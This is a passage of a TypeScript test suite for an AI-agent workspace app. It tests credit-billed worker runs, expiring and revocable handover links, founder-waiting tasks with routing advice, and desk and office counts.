  const res = (await one.callTool({ name: "desk_task_ask", arguments: { task: plain.id, question: "Welche Preise genau?" } })) as { isError?: boolean };
  expect(res.isError).toBeFalsy();
  expect(await ops.taskGet(w.id, plain.id)).toMatchObject({ state: "input_required" });
  await one.close();
});
test("Workers on credits: a level instead of a key, paid in credits by what they used, waiting when none are left", async () => {
  const { workerRunTask } = await import("../worker");
  const w = await ops.ensureWorkspace({ id: "u-worker-credits", name: "Credits" }, "de");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "de" as const };
  const whole = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "de" as const };
  await ops.roleSave(human, { key: "fach", name: "Fachkraft", skillKeys: [] });
  const setup = { roleKey: "fach", source: "platform" as const, tier: "specialist" as const, maxCredits: 10, maxSteps: 10, webHosts: [] };
  const before = process.env.ADVISOR_KEY;
  try {
    // Without the platform's key on this server there is no level to choose.
    delete process.env.ADVISOR_KEY;
    expect(ops.platformWorker("specialist")).toBeNull();
    await expect(ops.workerSave(human, setup)).rejects.toThrow(/platform's model is not set up/);
    process.env.ADVISOR_KEY = "sk-platform-test-123";
    // No key and no budget of its own: the credits are the limit.
    expect(await ops.workerSave(human, setup)).toMatchObject({ source: "platform", tier: "specialist", model: "claude-sonnet-5-5", maxCredits: 10 });
    expect(JSON.stringify(await ops.journalQuery(w.id, { type: "worker.saved" }))).not.toContain("sk-platform");
    await expect(ops.workerSave(human, { ...setup, maxCredits: 0 })).rejects.toThrow(/Credits per run/);
    expect(ops.workerCredits(0)).toBe(0);
    expect(ops.workerCredits(0.04)).toBe(1);
    expect(ops.workerCredits(0.0401)).toBe(2);

    const body = "## Ziel\nTexte prüfen.\n## Eingaben\nWir liefern schnell.\n## Schritte\nLesen.\n## Ausgabe\nListe.\n## Fertig wenn\nGeprüft.\n## Nicht tun\nNichts erfinden.";
    // Each step costs 0.03 $ at Sonnet's prices (10,000 in, 1,000 out): three steps are 0.09 $, three credits.
    let n = 0;
    const ask: import("@/lib/llm").LlmAsk = async (cfg) => {
      expect(cfg).toMatchObject({ key: "sk-platform-test-123", model: "claude-sonnet-5-5", cache: true });
      n++;
      return n < 3 ? { text: "", calls: [{ id: `a${n}`, name: "desk_task_get", args: {} }], tokensIn: 10_000, tokensOut: 1_000 } : { text: "Fertig.", calls: [], tokensIn: 10_000, tokensOut: 1_000 };
    };
    const web: import("@/lib/public-fetch").PublicGet = async () => { throw new Error("no web"); };
    const left = (await ops.planUsage(w.id)).credits.left;
    const task = await ops.taskGive(whole, { to: "fach", title: "Prüfen", body });
    expect(await workerRunTask(w.id, task.id, { ask, web })).toBe("done");
    const run = await ops.workerRunFor(w.id, task.id);
    expect(run).toMatchObject({ status: "done", paid: "credits", credits: 3, expenseKey: null });
    expect((await ops.planUsage(w.id)).credits.left).toBe(left - 3);
    expect((await ops.journalQuery(w.id, { type: "credit.used" }))[0].details).toMatchObject({ what: "worker", credits: 3 });
    expect((await ops.budgetView(w.id)).unbudgeted).toEqual([]);

    // No credits left: the run waits where it is, the human is told once, and it goes on when credits come.
    await ops.creditSpend(human, "worker", (await ops.planUsage(w.id)).credits.left);
    n = 0;
    const second = await ops.taskGive(whole, { to: "fach", title: "Noch einmal", body });
    expect(await workerRunTask(w.id, second.id, { ask, web })).toBe("waiting");
    expect(await ops.workerRunFor(w.id, second.id)).toMatchObject({ status: "waiting", waitingOn: null, reason: "credits", steps: 0 });
    expect((await ops.itemList(w.id, "to_human", "open")).filter((i) => i.title === "Deine AI-Mitarbeiter warten auf Credits")).toHaveLength(1);
    expect((await ops.workerRunsDue()).some((d) => d.taskId === second.id)).toBe(true);
    expect(await workerRunTask(w.id, second.id, { ask, web })).toBe("waiting");
    await ops.creditGrant(human, 10);
    expect(await workerRunTask(w.id, second.id, { ask, web })).toBe("done");
    expect(await ops.workerRunFor(w.id, second.id)).toMatchObject({ status: "done", credits: 3 });

    // The most a run may take stops it: two credits allowed, the third step would pass them.
    await ops.workerSave(human, { ...setup, maxCredits: 2 });
    n = 0;
    const third = await ops.taskGive(whole, { to: "fach", title: "Zu teuer", body });
    expect(await workerRunTask(w.id, third.id, { ask, web })).toBe("failed");
    expect(await ops.taskGet(w.id, third.id)).toMatchObject({ state: "failed", result: expect.stringContaining("2 credits") });
  } finally {
    if (before === undefined) delete process.env.ADVISOR_KEY;
    else process.env.ADVISOR_KEY = before;
  }
});
test("Handover links: the AI the human carries a handover to reads its material and hands in, for a while and no longer", async () => {
  const route = await import("@/app/api/h/[token]/route");
  const w = await ops.ensureWorkspace({ id: "u-handover-link", name: "Link" }, "de");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "de" as const };
  const whole = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "de" as const };
  await ops.roleSave(human, { key: "texter", name: "Texter", skillKeys: [], way: "by_hand", thinker: "ChatGPT" });
  const draft = await ops.documentCreate(whole, { title: "Startseite", text: "Wir liefern in 24 Stunden." });
  const body = "## Ziel\nPrüfen.\n## Eingaben\nSiehe Material.\n## Schritte\nLesen.\n## Ausgabe\nListe.\n## Fertig wenn\nGeprüft.\n## Nicht tun\nNichts erfinden.";
  const task = await ops.taskGive(whole, { to: "texter", title: "Startseite prüfen", body, documents: [draft.id] });

  // The link comes with the handover; its token is never in the journal.
  const link = (await ops.handoverLinkFor(w.id, task.id))!;
  expect(link.token).toMatch(/^hl_/);
  expect(link.expiresAt.getTime() - Date.now()).toBeGreaterThan((ops.HANDOVER.linkHours - 1) * 3600_000);
  expect(JSON.stringify(await ops.journalQuery(w.id, { refs: [{ kind: "item", key: task.id }], limit: 50 }))).not.toContain(link.token);

  // Behind it: the handover with its material and how to hand in; the opening is journalled.
  const get = (token: string) => route.GET(new Request(`http://x/api/h/${token}`), { params: Promise.resolve({ token }) });
  const post = (token: string, text: string, type = "text/plain") => route.POST(new Request(`http://x/api/h/${token}`, { method: "POST", body: text, headers: { "content-type": type } }), { params: Promise.resolve({ token }) });
  const page = await get(link.token);
  expect(page.status).toBe(200);
  const text = await page.text();
  expect(text).toContain("Startseite prüfen");
  expect(text).toContain("Wir liefern in 24 Stunden.");
  expect(text).toContain("POST");
  expect((await ops.journalQuery(w.id, { type: "handover.link.opened" })).length).toBe(1);

  // Handing in through it: a source like a pasted answer, from the link, for the giver to check.
  expect((await post(link.token, JSON.stringify({ answer: "- 24 Stunden → einem Tag" }), "application/json")).status).toBe(200);
  const answered = await ops.taskGet(w.id, task.id);
  expect(answered.handover).toMatchObject({ answered: true, answer: "- 24 Stunden → einem Tag" });
  const [entry] = await ops.journalQuery(w.id, { type: "handover.answered", refs: [{ kind: "item", key: task.id }] });
  expect(entry.actor).toBe(`link:${link.id}`);
  expect((await post(link.token, "   ")).status).toBe(422);

  // Revoked, it holds no longer; a new one does, and ends the one before.
  await expect(ops.handoverLinkRevoke(whole, task.id)).rejects.toThrow(/Only the human/);
  await ops.handoverLinkRevoke(human, task.id);
  expect((await get(link.token)).status).toBe(404);
  expect(await ops.handoverLinkFor(w.id, task.id)).toBeNull();
  const fresh = await ops.handoverLinkCreate(human, task.id);
  expect((await get(fresh.token)).status).toBe(200);
  expect((await get("hl_wrongwrongwrongwrongwrong")).status).toBe(404);

  // Run out: no longer.
  const { getDb, schema } = await import("@/db");
  const { eq } = await import("drizzle-orm");
  await (await getDb()).update(schema.handoverLinks).set({ expiresAt: new Date(Date.now() - 1000) }).where(eq(schema.handoverLinks.id, fresh.id));
  expect((await get(fresh.token)).status).toBe(404);

  // Closed handover: its link holds no longer either.
  const again = await ops.handoverLinkCreate(human, task.id);
  await ops.itemResolve(whole, task.id, "done", "Übernommen.", undefined, { verdict: "accepted" });
  expect((await get(again.token)).status).toBe(404);
  expect((await post(again.token, "noch was")).status).toBe(404);

  // Only for a handover by hand.
  await ops.roleSave(human, { key: "product", name: "Product", skillKeys: [] });
  const plain = await ops.taskGive(whole, { to: "product", title: "Normal", body: "Mach das." });
  await expect(ops.handoverLinkCreate(human, plain.id)).rejects.toThrow(/by hand/);
});
test("A task that waits on the founder is counted, stands on the desk and goes back to the AI from there", async () => {
  const w = await ops.ensureWorkspace({ id: "u-founder-tasks", email: "founder-tasks@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  for (const [key, name] of [["growth", "Growth"], ["ads", "Ads"], ["books", "Books"]]) await ops.roleSave(human, { key, name, skillKeys: [] });
  await ops.roleSave(human, { key: "growth", name: "Growth", skillKeys: [], reportsTo: "cofounder" });
  await ops.roleSave(human, { key: "ads", name: "Ads", skillKeys: [], reportsTo: "growth" });
  await ops.roleSave(human, { key: "books", name: "Books", skillKeys: [], reportsTo: "cofounder" });
  const cof = { workspaceId: w.id, actor: "agent:Claude", locale: "en" as const };
  const ads = { ...cof, roleKey: "ads" };
  expect(await ops.deskToday(w.id)).toMatchObject({ asks: [], columns: [{ key: "growth", still: false }, { key: "books", still: false }] });

  const task = await ops.taskGive(cof, { to: "ads", title: "Open the ad account" });
  await ops.taskNote(ads, task.id, { note: "Only the founder can confirm the card.", waitsOn: "founder" });
  expect(await ops.founderWaiting(w.id)).toMatchObject({ count: 1, questions: 0, tasks: 1, canWait: 0 });
  expect((await ops.founderTasks(w.id)).map((t) => t.id)).toEqual([task.id]);
  let desk = await ops.deskToday(w.id);
  expect(desk.asks).toMatchObject([{ kind: "task", id: task.id, by: "ads", why: "Only the founder can confirm the card.", canWait: false }]);
  // Who works under a member stands in that member's column, so its standstill shows there.
  expect(desk.columns).toMatchObject([{ key: "growth", waits: 1, still: true }, { key: "books", waits: 0, still: false }]);

  // Asked about the same task, it is one thing that waits, not two.
  const question = await ops.itemCreate(ads, { direction: "to_human", kind: "request", title: "Which card may I use?", taskId: task.id });
  expect(await ops.founderWaiting(w.id)).toMatchObject({ count: 1, questions: 1, tasks: 0 });
  await ops.itemResolve(human, question.id, "done", "The blue one.");
  expect(await ops.founderWaiting(w.id)).toMatchObject({ count: 1, questions: 0, tasks: 1 });

  // One that can wait stands last and stops nobody.
  await ops.itemCreate({ ...cof, roleKey: "books" }, { direction: "to_human", kind: "request", title: "Rename the folder?", canWait: true });
  desk = await ops.deskToday(w.id);
  expect(desk.asks.map((a) => [a.kind, a.canWait])).toEqual([["task", false], ["question", true]]);
  expect(desk.columns[1]).toMatchObject({ waits: 0, still: false });

  // Done or given back it is the AI's again, still open, with what the founder said on it. Only the founder answers.
  await expect(ops.founderTaskAnswer(ads, task.id, "done")).rejects.toThrow(/human/);
  await ops.founderTaskAnswer(human, task.id, "back", "Take the invoice instead.");
  expect((await ops.taskGet(w.id, task.id))).toMatchObject({ state: "working", waitingFor: "us" });
  const [entry] = await ops.journalQuery(w.id, { type: "task.noted", limit: 1 });
  expect((entry.details as { note: string }).note).toMatch(/without them.*Take the invoice instead\./);
  expect(await ops.founderWaiting(w.id)).toMatchObject({ count: 1, tasks: 0, canWait: 1 });
  await expect(ops.founderTaskAnswer(human, task.id, "done")).rejects.toThrow(/any more/);
  await expect(ops.founderTaskAnswer(human, "nope", "done")).rejects.toThrow(/any more/);
});

test("A task that waits on the founder says what is recommended, and the founder hands it to whom they like", async () => {
  const w = await ops.ensureWorkspace({ id: "u-advice", email: "advice@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const cof = { workspaceId: w.id, actor: "agent:Claude", locale: "en" as const };
  await ops.roleSave(human, { key: "chief", name: "Chief of Staff", skillKeys: [], reportsTo: "founder" });
  await ops.roleSave(human, { key: "reach", name: "Reach", skillKeys: [], reportsTo: "cofounder" });
  await ops.roleSave(human, { key: "spar", name: "Sparring partner", skillKeys: [], reportsTo: "cofounder" });
  await ops.roleSave(human, { key: "press", name: "Press", skillKeys: [], way: "by_hand", thinker: "Gemini" });
  const reach = { ...cof, roleKey: "reach" }, spar = { ...cof, roleKey: "spar" };
  const self = { do: "self", text: "Sign in to Bing with your Microsoft account." };

  // Advice belongs to a wait on the founder, says something, and names somebody who can take it.
  await expect(ops.taskGive(cof, { title: "Sign in", advice: self })).rejects.toThrow(/waitsOn founder/);
  await expect(ops.taskGive(cof, { title: "Sign in", waitsOn: "founder", advice: { do: "self", text: " " } })).rejects.toThrow(/recommend/);
  await expect(ops.taskGive(cof, { title: "Sign in", waitsOn: "founder", advice: { do: "hand", to: "press", text: "They know it best." } })).rejects.toThrow(/hand a task/);
  await expect(ops.taskGive(cof, { title: "Sign in", waitsOn: "founder", advice: { do: "leave", text: "They know it best." } })).rejects.toThrow(/advice.do/);

  // Put on the founder without one, it comes back in the briefing of whoever has it.
  const task = await ops.taskGive(spar, { to: "reach", title: "Connect Bing", waitsOn: "founder" });
  const missing = async () => ((await ops.briefing(w.id, "reach")) as { adviceMissing?: { tasks: { id: string }[] } }).adviceMissing?.tasks.map((t) => t.id);
  expect(await missing()).toEqual([task.id]);
  await ops.taskNote(reach, task.id, { note: "Checked again.", advice: self });
  expect(await missing()).toBeUndefined();
  const [entry] = await ops.journalQuery(w.id, { type: "task.noted", limit: 1 });
  expect(entry.details).toMatchObject({ place: { advice: self }, before: { advice: null } });

  // The card has it, and whom it can go to: the main AI once, by the name of the member it is; nobody by hand.
  const card = async () => (await ops.deskToday(w.id)).asks.find((a) => a.id === task.id)!;
  expect(await card()).toMatchObject({ advice: self, handTo: [{ key: "cofounder", name: "Chief of Staff", has: false }, { key: "reach", has: true }, { key: "spar", has: false }] });
  expect((await ops.appDecisions(w.id)).find((d) => d.id === task.id)!.body).toMatch(/^Recommendation: do it yourself\. Sign in to Bing/);

  // To the main AI, although a member gave it: the task moves, the advice is gone and the next step says what to do.
  await expect(ops.founderTaskAnswer(human, task.id, "back", "", "press")).rejects.toThrow(/by hand/);
  await ops.founderTaskAnswer(human, task.id, "back", "Tell me what to do.", "cofounder");
  let now = await ops.taskGet(w.id, task.id);
  expect(now).toMatchObject({ to: null, from: "spar", waitingFor: "us", next: expect.stringMatching(/handed this to you/) });
  expect(now.advice).toBeUndefined();

  // Back on the founder, and on to the member that once gave it: it is that member's own from now on.
  await ops.taskNote(cof, task.id, { note: "Needs the sign-in.", waitsOn: "founder", advice: { do: "hand", to: "spar", text: "The sparring partner has the account." } });
  expect((await card()).advice).toEqual({ do: "hand", to: "spar", text: "The sparring partner has the account." });
  await ops.founderTaskAnswer(human, task.id, "back", "", "spar");
  now = await ops.taskGet(w.id, task.id);
  expect(now).toMatchObject({ to: "spar", from: null, waitingFor: "us" });
  expect(((await ops.briefing(w.id, "spar")) as { tasksFromYourTeam?: { id: string }[] }).tasksFromYourTeam?.map((t) => t.id)).toContain(task.id);
});

test("The office counts what waits on the founder as the desk does: questions and tasks that stand still", async () => {
  const w = await ops.ensureWorkspace({ id: "u-office-waits", email: "office-waits@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const cof = { workspaceId: w.id, actor: "agent:Co-Founder", locale: "en" as const };
  await ops.roleSave(human, { key: "tours", name: "Tours", skillKeys: [] });
  const base = (await ops.founderWaiting(w.id)).count;
  const draft = await ops.taskGive(cof, { to: "tours", title: "Release the draft", waitsOn: "founder" });
  const tickets = await ops.taskGive(cof, { title: "Buy the tickets", waitsOn: "founder" });
  await ops.taskGive(cof, { to: "tours", title: "Ask the campsite", waitsOn: "them" });

  const office = await ops.teamOffice(w.id);
  expect(office.you).toMatchObject({ needsYou: base + 2 });
  expect(office.you.needsYou).toBe((await ops.founderWaiting(w.id)).count);
  expect(office.members.find((m) => m.key === "tours")).toMatchObject({ needsYou: 1, firstNeed: "Release the draft" });
  // The agent's own page shows it too, and what names no member is the main AI's.
  expect((await ops.memberView(w.id, "tours")).needsYou).toEqual([expect.objectContaining({ id: draft.id, kind: "task" })]);
  expect((await ops.memberView(w.id, "cofounder")).needsYou.map((i) => i.id)).toContain(tickets.id);

  // Who is at work is one count for the desk and the Office: who said so, not who merely left a trace just now.
  expect(ops.officeAtWork(office)).toEqual([]);
  expect((await ops.deskToday(w.id)).atWork).toBe(0);
  const route = await ops.taskGive(cof, { to: "tours", title: "Plan the coast route" });
  await ops.taskNote({ ...cof, roleKey: "tours" }, route.id, { note: "Started.", working: true });
  expect(ops.officeAtWork(await ops.teamOffice(w.id))).toEqual(["tours"]);
  expect(await ops.deskToday(w.id)).toMatchObject({ atWork: 1, main: { atWork: false } });
});

test("An entry of the desk's day carries what a click on it shows: its report in full, who does it and what it is for", async () => {
  const w = await ops.ensureWorkspace({ id: "u-desk-entry", email: "desk-entry@b.c" }, "en");
  const human = { workspaceId: w.id, actor: "human:Test", locale: "en" as const };
  const cof = { workspaceId: w.id, actor: "agent:Claude", locale: "en" as const };
  await ops.roleSave(human, { key: "growth", name: "Growth", skillKeys: [] });
  const at = "23:59";
  const plan = await ops.scheduleSave(cof, { title: "Morning look", instructions: "Read the numbers.", roleKey: "growth", recurrence: { freq: "daily", time: at } });
  const [due] = (await ops.deskToday(w.id)).entries;
  expect(due).toMatchObject({ title: "Morning look", by: "growth", instructions: "Read the numbers.", recurrence: { freq: "daily", time: at }, runId: null, summary: null });
  // The id is what the link into the timetable names the entry by.
  expect(due.id).toBe(`${plan.id}|${due.at.getTime()}`);
  const run = await ops.runStart(cof, plan.id, due.at);
  await ops.runFinish(cof, run.runId, "done", "Read them all; everything is fine.", { notable: "Visits doubled.", deviation: "Skipped the ads." });
  expect((await ops.deskToday(w.id)).entries[0]).toMatchObject({ state: "done", runId: run.runId, summary: "Read them all; everything is fine.", notable: "Visits doubled.", deviation: "Skipped the ads.", missed: null });
});
